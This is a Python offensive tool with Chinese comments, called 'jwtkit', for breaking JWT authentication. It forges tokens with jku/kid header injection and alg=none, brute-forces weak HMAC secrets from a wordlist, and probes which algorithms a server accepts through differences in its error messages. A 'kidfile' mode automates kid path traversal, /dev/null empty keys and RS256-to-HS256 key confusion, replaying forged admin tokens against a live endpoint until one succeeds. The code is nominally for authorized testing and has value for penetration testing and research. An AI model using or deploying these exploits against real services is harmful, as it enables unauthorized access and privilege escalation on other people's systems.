#!/usr/bin/env python3
"""jwtkit —— JWT 检查/伪造/爆破(单文件,零依赖)。

定位:OAuth/OIDC/联邦身份面。decode 看载荷(敏感字段常直接在 payload),
forge 造 HS256 测试 token(含 jku/kid 头注入模板),crack 打弱 HMAC 密钥。
所有操作仅用于已授权测试。

用法:
  jwtkit.py decode <token>                 # header/payload pretty + 过期检查
  jwtkit.py jwks --secret S [--kid K]      # 生成 oct 对称键 JWKS(HS256)
  jwtkit.py forge --claims sub=alice,role=admin \
      [--secret S | --jwks-file F] [--header k=v,...] [--kid K] [--jku URL]
      # 密钥来自 --secret 或 JWKS 文件的 k(oct);--jku 指向可控 JWKS 的 URL,
      # 配合「把 jwks 上传到目标可读路径」构成联邦注入测试链
  jwtkit.py crack <token> --wordlist F [-t N]   # HS256 弱密钥爆破

输出:decode 走 stdout(pretty JSON);forge/crack/jwks 结果单一值直出,
便于命令替换 $(jwtkit.py forge ...)。错误退 1。
"""
from __future__ import annotations

import argparse
import base64
import concurrent.futures as cf
import hashlib
import hmac
import json
import re
import sys
import time
from pathlib import Path


def b64u(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).decode().rstrip("=")


def b64u_dec(s: str) -> bytes:
    s += "=" * (-len(s) % 4)
    return base64.urlsafe_b64decode(s)


def parse_kv(spec: str) -> dict[str, str]:
    out: dict[str, str] = {}
    for part in (spec or "").split(","):
        part = part.strip()
        if not part:
            continue
        if "=" not in part:
            raise ValueError(f"坏 k=v 片段: {part!r}")
        k, v = part.split("=", 1)
        out[k.strip()] = v.strip()
    return out


def jwt_hs256(header: dict, payload: dict, secret: bytes) -> str:
    signing = f"{b64u(json.dumps(header, separators=(',', ':')).encode())}." \
              f"{b64u(json.dumps(payload, separators=(',', ':')).encode())}"
    sig = hmac.new(secret, signing.encode(), hashlib.sha256).digest()
    return f"{signing}.{b64u(sig)}"


# ---------------- kidfile: kid 指本地文件时的伪造矩阵 ----------------
# 实战教训:网关用 token 头 kid 选本地文件当 HMAC 密钥(迁移笔记明示
# 「kid=任意可读文件、工程师会临时复用其它可读文件当密钥」)。此时
# 已知内容文件(静态资源 README/迁移笔记/旧公钥 PEM)+ 路径猜测矩阵
# 即可伪造。矩阵维度:①kid 路径形式 ②密钥内容变体(raw/strip/±换行/去BOM)
# ③(可选)RS256→HS256 混淆:旧公钥 PEM 当 HMAC 密钥。

KIDFILE_BASE_DIRS = ["/var/www/html/", "/var/www/", "/app/", "/code/",
                     "/opt/", "/srv/", "/opt/app/", "/var/app/"]
KIDFILE_SUBDIRS = ["", "keys/", "secret/", "config/", "public/",
                   "public/static/", "public/secret/", "static/"]


def kid_paths(basename: str, orig_kid: str) -> list[str]:
    """为一个 basename 生成 kid 路径形式(相对 ../×N + 绝对目录 × 子目录)。"""
    out = []
    bn = basename if "/" not in basename else basename.rsplit("/", 1)[-1]
    for k in range(0, 7):
        p = "../" * k + bn
        if p not in out:
            out.append(p)
    if orig_kid and orig_kid not in out:
        out.append(orig_kid)
    for base in KIDFILE_BASE_DIRS:
        for sub in KIDFILE_SUBDIRS:
            p = base + sub + bn
            if p not in out:
                out.append(p)
    return out


def key_variants(raw: bytes) -> list[tuple[str, bytes]]:
    vs = [("raw", raw)]
    s = raw.strip()
    if s != raw:
        vs.append(("strip", s))
    if not s.endswith(b"\n"):
        vs.append(("strip+nl", s + b"\n"))
    if not s.endswith(b"\r\n"):
        vs.append(("strip+crlf", s + b"\r\n"))
    if raw.startswith(b"\xef\xbb\xbf"):
        vs.append(("nobom", raw[3:]))
    return vs


def cmd_kidfile(a) -> int:
    import urllib.request
    # claims 基准:token payload 或 --claims
    claims: dict = {}
    if a.token:
        try:
            claims = json.loads(b64u_dec(a.token.split(".")[1]))
        except Exception as e:
            print(f"jwtkit: token 解析失败({e})", file=sys.stderr)
            return 1
    claims.update(parse_kv(a.claims) if a.claims else {})
    if a.role:
        claims["role"] = a.role
    if a.email:
        claims.setdefault("email", a.email)
    claims["exp"] = int(time.time()) + a.exp
    orig_kid = ""
    if a.token:
        try:
            orig_kid = json.loads(b64u_dec(a.token.split(".")[0])).get("kid", "")
        except Exception:
            pass
    # 密钥素材:--known name=/path(读内容)+ /dev/null + --pem
    knowns: list[tuple[str, bytes]] = []
    for spec in a.known or []:
        name, _, path = spec.partition("=")
        try:
            knowns.append((name, Path(path).read_bytes()))
        except OSError as e:
            print(f"jwtkit: 读 {path} 失败: {e}", file=sys.stderr)
    if a.pem:
        try:
            knowns.append(("RS256-pubkey-as-hmac", Path(a.pem).read_bytes()))
        except OSError as e:
            print(f"jwtkit: 读 {a.pem} 失败: {e}", file=sys.stderr)
    if not a.no_devnull:
        knowns.append(("devnull", b""))
        knowns.append(("devnull-nl", b"\n"))
    if not knowns:
        print("jwtkit: 需要 --known name=/path(已知内容文件)或 --pem 或不加 --no-devnull",
              file=sys.stderr)
        return 1
    if not (a.url and a.match):
        print("jwtkit: kidfile 需要 --url(验证端点)与 --match(成功正则)", file=sys.stderr)
        return 1
    names = sorted({n for n, _ in knowns})
    combos = []
    for name, raw in knowns:
        for vname, key in key_variants(raw):
            for kid in kid_paths(name, orig_kid):
                combos.append((name, vname, kid, key))
    print(f"[kidfile] 素材 {len(knowns)} × 变体 → {len(combos)} 组合,"
          f"逐组签发并打 {a.url}")
    tried = 0
    for name, vname, kid, key in combos:
        tok = jwt_hs256({"kid": kid, "typ": "JWT", "alg": "HS256"}, claims, key)
        tried += 1
        try:
            req = urllib.request.Request(a.url)
            req.add_header("Cookie", f"{a.cookie_name}={tok}")
            with urllib.request.urlopen(req, timeout=a.timeout) as resp:
                body = resp.read(8000).decode(errors="replace")
                code = resp.status
        except urllib.error.HTTPError as e:
            body = e.read(8000).decode(errors="replace")
            code = e.code
        except Exception:
            continue
        if re.search(a.match, body, re.I):
            print(f"[HIT] kid={kid!r} key={name}/{vname} -> HTTP {code} 命中 {a.match!r}")
            print(f"  token: {tok}")
            print(f"  提示: 命中组合即网关实际加载的 kid→密钥映射;"
                  f"换个 claims(role=admin)重签即可")
            return 0
    print(f"[miss] {tried} 组合未命中:①换 --known 素材(页面能读到的任何静态文件)"
          f"②扩 kid 路径(KIDFILE_BASE_DIRS/SUBDIRS 源码内改)③先 crack 弱密钥"
          f"④RS256→HS256 混淆需真实公钥 PEM(--pem)⑤密钥可能是 JSON(keys.json 类)")
    return 1


def kidfile_selftest() -> int:
    # 1) kid 路径生成覆盖相对/绝对
    paths = kid_paths("README.md", "prod.key")
    assert "README.md" in paths and "../README.md" in paths
    assert "/var/www/html/keys/README.md" in paths and "prod.key" in paths
    # 2) 密钥变体
    vs = dict(key_variants(b" some static dir \n"))
    assert vs["raw"] == b" some static dir \n" and vs["strip"] == b"some static dir"
    assert vs["strip+nl"] == b"some static dir\n"
    # 3) 签发→本地验证端点(像真网关一样重算 HMAC 验签 + 查 role)
    import http.server, threading
    secret = b"static assets readme\n"
    class H(http.server.BaseHTTPRequestHandler):
        def log_message(self, *x):  # noqa: D102
            pass

        def _hmac_check(self, tok: str) -> bool:
            try:
                h, p, s = tok.split(".")
                good = hmac.new(secret, f"{h}.{p}".encode(), hashlib.sha256).digest()
                if b64u(good) != s:
                    return False
                return json.loads(b64u_dec(p)).get("role") == "admin"
            except Exception:
                return False

        def do_GET(self):
            ck = self.headers.get("Cookie", "")
            m = re.search(r"token=([^\s;]+)", ck)
            if m and self._hmac_check(m.group(1)):
                body = b"welcome admin"
                self.send_response(200)
            else:
                body = b"please login"
                self.send_response(403)
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)
    srv = http.server.HTTPServer(("127.0.0.1", 0), H)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    # 用本地文件喂素材(内容=密钥),跑完整矩阵
    import tempfile, os
    fd, p = tempfile.mkstemp(suffix=".md")
    os.write(fd, secret)
    os.close(fd)
    class A:  # noqa: D106
        token = ""
        claims = ""
        role = "admin"
        email = "admin@example.com"
        exp = 3600
        known = [f"README.md={p}"]
        pem = ""
        no_devnull = True
        url = f"http://127.0.0.1:{srv.server_port}/control.php"
        match = "welcome admin"
        cookie_name = "token"
        timeout = 5
    try:
        rc = cmd_kidfile(A())
        assert rc == 0, "矩阵未命中(签名/请求逻辑坏)"
    finally:
        srv.shutdown()
        os.unlink(p)
    print("jwtkit kidfile selftest: PASS(路径矩阵/密钥变体/签发命中)")
    return 0


def cmd_decode(token: str) -> int:
    parts = token.strip().split(".")
    if len(parts) != 3:
        print(f"jwtkit: 非 JWS 三段结构({len(parts)} 段)", file=sys.stderr)
        return 1
    try:
        header = json.loads(b64u_dec(parts[0]))
        payload = json.loads(b64u_dec(parts[1]))
    except Exception as e:
        print(f"jwtkit: 解码失败: {e}", file=sys.stderr)
        return 1
    print("== header ==")
    print(json.dumps(header, indent=2, ensure_ascii=False))
    print("== payload ==")
    print(json.dumps(payload, indent=2, ensure_ascii=False))
    exp = payload.get("exp")
    if isinstance(exp, (int, float)):
        left = exp - time.time()
        print(f"== exp: {'有效' if left > 0 else '已过期'}"
              f"({left:+.0f}s, {time.strftime('%F %T', time.localtime(exp))}) ==")
    return 0


def cmd_jwks(secret: str, kid: str) -> int:
    jwks = {"keys": [{"kty": "oct", "kid": kid, "alg": "HS256", "use": "sig",
                      "k": b64u(secret.encode())}]}
    print(json.dumps(jwks, indent=2))
    return 0


def cmd_forge(claims: dict[str, str], header_extra: dict[str, str],
              secret: str, jwks_file: str, kid: str, jku: str, alg: str = "") -> int:
    # alg=none：服务端"只验结构不验签"或信任 header 里的 alg 时一发命中
    want_none = alg.lower() == "none" or any(
        str(v).lower() == "none" for k, v in (header_extra or {}).items() if k == "alg")
    if want_none:
        header: dict = {"alg": "none", "typ": "JWT"}
        if kid:
            header["kid"] = kid
        if jku:
            header["jku"] = jku
        header.update({k: v for k, v in (header_extra or {}).items()})
        header["alg"] = "none"
        payload = {k: _maybe_json(v) for k, v in claims.items()}
        tok = (b64u(json.dumps(header, separators=(",", ":")).encode()) + "." +
               b64u(json.dumps(payload, separators=(",", ":")).encode()) + ".")
        print(tok)
        print("# alg=none；若被拒再试 'None'/'NONE' 大小写与空/任意签名后缀",
              file=sys.stderr)
        return 0
    if not secret and not jwks_file:
        print("jwtkit: 需要 --secret 或 --jwks-file（或 --alg none）", file=sys.stderr)
        return 1
    if jwks_file:
        data = json.loads(Path(jwks_file).read_text(encoding="utf-8"))
        keys = data.get("keys") or [data]
        match = next((k for k in keys if not kid or k.get("kid") == kid), keys[0])
        if match.get("kty") != "oct":
            print(f"jwtkit: 仅支持 oct 对称键(得到 {match.get('kty')})",
                  file=sys.stderr)
            return 1
        secret = b64u_dec(match["k"]).decode()
        kid = kid or match.get("kid", "")
    header: dict = {"alg": alg or "HS256", "typ": "JWT"}
    if kid:
        header["kid"] = kid
    if jku:
        header["jku"] = jku
    header.update(header_extra)
    payload = {k: _maybe_json(v) for k, v in claims.items()}
    print(jwt_hs256(header, payload, secret.encode()))
    return 0


def _maybe_json(v: str):
    v = v.strip()
    if v.startswith(("[", "{")):
        try:
            return json.loads(v)
        except json.JSONDecodeError:
            pass
    # 数字/布尔尽量转原生
    if v.lower() in ("true", "false"):
        return v.lower() == "true"
    try:
        return int(v)
    except ValueError:
        return v


def cmd_crack(token: str, wordlist: str, threads: int) -> int:
    parts = token.strip().split(".")
    if len(parts) != 3:
        print("jwtkit: 非 JWS 三段结构", file=sys.stderr)
        return 1
    header = json.loads(b64u_dec(parts[0]))
    if header.get("alg") != "HS256":
        print(f"jwtkit: crack 仅支持 HS256(得到 {header.get('alg')})",
              file=sys.stderr)
        return 1
    words = [w.rstrip("\n") for w in
             Path(wordlist).read_text(encoding="utf-8").splitlines()
             if w.strip()]
    signing = f"{parts[0]}.{parts[1]}".encode()
    target = b64u_dec(parts[2])

    def test(w: str) -> str | None:
        return w if hmac.new(w.encode(), signing, hashlib.sha256).digest() == target \
            else None

    with cf.ThreadPoolExecutor(max_workers=threads) as ex:
        for r in ex.map(test, words):
            if r is not None:
                print(r)
                print(f"# crack: 命中(共试 {len(words)})", file=sys.stderr)
                return 0
    print(f"# crack: 未命中({len(words)} 条)", file=sys.stderr)
    return 1


def cmd_algprobe(a) -> int:
    """算法探测(实战教训):黑盒 JWT 校验器对「不支持的 alg」和「签名/密钥
    错」返回**不同错误文案**。用假签名逐个 alg 提交,把响应按文案聚类——
    与「unsupported algorithm」主簇不同的那个 alg 即被接受,随后:
      HS256 → jwtkit jwks --secret S + forge --secret S(或 jku 自托管)
      RS/ES → forge 需真私钥;若端点吃 jku 头,自托管 JWKS 更快
    """
    try:
        import requests
    except ImportError:
        print("algprobe needs `requests`", file=sys.stderr)
        return 2
    algs = ["RS256", "ES256", "HS256", "RS512", "PS256", "ES384", "HS512",
            "none"]
    claims = parse_kv(a.claims)
    hdr_extra = parse_kv(a.header) if a.header else {}
    sess = requests.Session()
    headers = {"Authorization": f"Bearer {a.bearer}"} if a.bearer else {}
    groups: dict[str, list[str]] = {}
    detail: dict[str, tuple[int, str]] = {}
    for alg in algs:
        hdr = {"alg": alg, "typ": "JWT", **hdr_extra}
        signing_input = b64u(json.dumps(hdr).encode()) + "." + b64u(json.dumps(claims).encode())
        tok = signing_input + "." + b64u(b"fakesig")
        try:
            if a.json:
                r = sess.post(a.url, json={a.field: tok}, headers=headers,
                              timeout=a.timeout)
            elif a.method == "GET":
                r = sess.get(a.url, params={a.field: tok}, headers=headers,
                             timeout=a.timeout)
            else:
                r = sess.post(a.url, data={a.field: tok}, headers=headers,
                              timeout=a.timeout)
            snippet = re.sub(r"\s+", " ", r.text or "")[:120]
            detail[alg] = (r.status_code, snippet)
        except Exception as e:
            snippet = f"ERR {type(e).__name__}"
            detail[alg] = (0, snippet)
        key = re.sub(r"[0-9a-f]{8,}|[0-9]{4,}", "N", snippet)  # 去随机量
        groups.setdefault(key, []).append(alg)
    main_grp = max(groups.values(), key=len)
    print("[algprobe] 响应聚类:")
    for alg in algs:
        st, snip = detail[alg]
        dev = " ◀ 与主簇不同!" if alg not in main_grp else ""
        print(f"  {alg:7} {st} {snip[:90]}{dev}")
    odd = [alg for alg in algs if alg not in main_grp]
    if odd:
        print(f"\n[algprobe] 被接受的算法: {odd}")
        if "HS256" in odd:
            print("[algprobe] 下一步: jwtkit.py jwks --secret <S> 生成 oct JWKS;"
                  " 若端点支持 jku 头,把 JWKS 放到可读路径后 forge --jku <路径>")
        elif any(x in odd for x in ("RS", "ES", "PS")):
            print("[algprobe] 下一步: 生成对应密钥对;或优先试 jku/x5u 自托管路径")
    else:
        print("\n[algprobe] 所有 alg 错误一致——可能端点不看 alg 或另有门槛")
    return 0


def main(argv: list[str] | None = None) -> int:
    ap = argparse.ArgumentParser(prog="jwtkit", description="JWT 检查/伪造/爆破")
    sub = ap.add_subparsers(dest="cmd", required=True)
    p = sub.add_parser("decode", help="解码 header/payload")
    p.add_argument("token")
    p = sub.add_parser("jwks", help="生成 oct JWKS")
    p.add_argument("--secret", required=True)
    p.add_argument("--kid", default="legacy-1")
    p = sub.add_parser("forge", help="签发 HS256 测试 token")
    p.add_argument("--claims", required=True, help="k=v,k=v(值自动尝试 JSON/数字)")
    p.add_argument("--secret", default="")
    p.add_argument("--jwks-file", default="")
    p.add_argument("--header", default="", help="额外 header k=v,k=v")
    p.add_argument("--kid", default="")
    p.add_argument("--jku", default="")
    p.add_argument("--alg", default="", help="HS256|none（none=空签名篡改）")
    p = sub.add_parser("crack", help="HS256 弱密钥爆破")
    p.add_argument("token")
    p.add_argument("--wordlist", required=True)
    p.add_argument("-t", "--threads", type=int, default=8)
    p = sub.add_parser("algprobe", help="算法探测:假签名遍历 alg,错误梯度定位被接受算法")
    p.add_argument("--url", required=True, help="token 提交端点")
    p.add_argument("--field", default="identity_token")
    p.add_argument("--claims", default="sub=probe,iss=probe",
                   help="payload k=v,k=v")
    p.add_argument("--header", default="", help="额外 header k=v,k=v(如 kid=xx,jku=/files/x.json)")
    p.add_argument("--method", default="POST", choices=["POST", "GET"])
    p.add_argument("--json", action="store_true", help="以 JSON 体提交")
    p.add_argument("--bearer", default="", help="附带 Authorization: Bearer ...")
    p.add_argument("--timeout", type=float, default=10)
    p = sub.add_parser("kidfile", help="kid=本地可读文件时的伪造矩阵(路径形式×密钥变体)")
    p.add_argument("token", nargs="?", default="", help="原 token(取 claims/kid 基准)")
    p.add_argument("--claims", default="", help="覆盖 claims,k=v,k=v")
    p.add_argument("--role", default="admin", help="目标 role(默认 admin)")
    p.add_argument("--email", default="", help="email(默认沿用原 token)")
    p.add_argument("--exp", type=int, default=3600)
    p.add_argument("--known", action="append", help="已知内容文件 name=/本地路径,可重复")
    p.add_argument("--pem", default="", help="RS256 公钥 PEM 路径(混淆攻击)")
    p.add_argument("--no-devnull", action="store_true", help="不试 /dev/null 空密钥")
    p.add_argument("--url", default="", help="验证端点(带 cookie 重放)")
    p.add_argument("--cookie-name", default="token")
    p.add_argument("--match", default="", help="成功判定正则(如 '管理员|welcome admin')")
    p.add_argument("--timeout", type=float, default=8)
    p.add_argument("--kidfile-selftest", action="store_true")

    a = ap.parse_args(argv)
    if a.cmd == "kidfile" and getattr(a, "kidfile_selftest", False):
        return kidfile_selftest()
    if a.cmd == "decode":
        return cmd_decode(a.token)
    if a.cmd == "jwks":
        return cmd_jwks(a.secret, a.kid)
    if a.cmd == "forge":
        try:
            return cmd_forge(parse_kv(a.claims), parse_kv(a.header), a.secret,
                             a.jwks_file, a.kid, a.jku, getattr(a, "alg", ""))
        except ValueError as e:
            print(f"jwtkit: {e}", file=sys.stderr)
            return 1
    if a.cmd == "algprobe":
        return cmd_algprobe(a)
    if a.cmd == "kidfile":
        return cmd_kidfile(a)
    return cmd_crack(a.token, a.wordlist, a.threads)


if __name__ == "__main__":
    sys.exit(main())
